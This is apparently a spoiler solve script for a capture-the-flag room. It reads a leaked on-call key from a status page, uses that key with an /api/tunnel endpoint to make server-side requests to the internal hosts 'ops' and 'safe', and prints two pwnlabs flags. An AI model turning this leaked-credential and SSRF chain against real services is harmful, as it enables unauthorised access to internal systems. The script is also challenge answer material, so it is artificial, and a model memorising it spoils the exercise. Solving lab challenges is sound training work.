"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import re
import sys

import requests

url = sys.argv[1]
# The status page leaks the on-call key.
key = re.search(r"on-call key is (\S+)", requests.get(url + "/status", timeout=10).text)[1]


def tunnel(host, port=8080, path="/"):
    return requests.post(url + "/api/tunnel", json={"key": key, "host": host, "port": port, "path": path}, timeout=10).json()


ops = tunnel("ops")["text"]
print(ops)
# The dashboard names the safe and its quiet port.
host, port = re.search(r"\n\s*safe\s+:(\d+)", ops) and ("safe", int(re.search(r"\n\s*safe\s+:(\d+)", ops)[1]))
safe = tunnel(host, port)["text"]
print(safe)
print(re.search(r"pwnlabs\{\w+\}", ops)[0])
print(re.search(r"pwnlabs\{\w+\}", safe)[0])
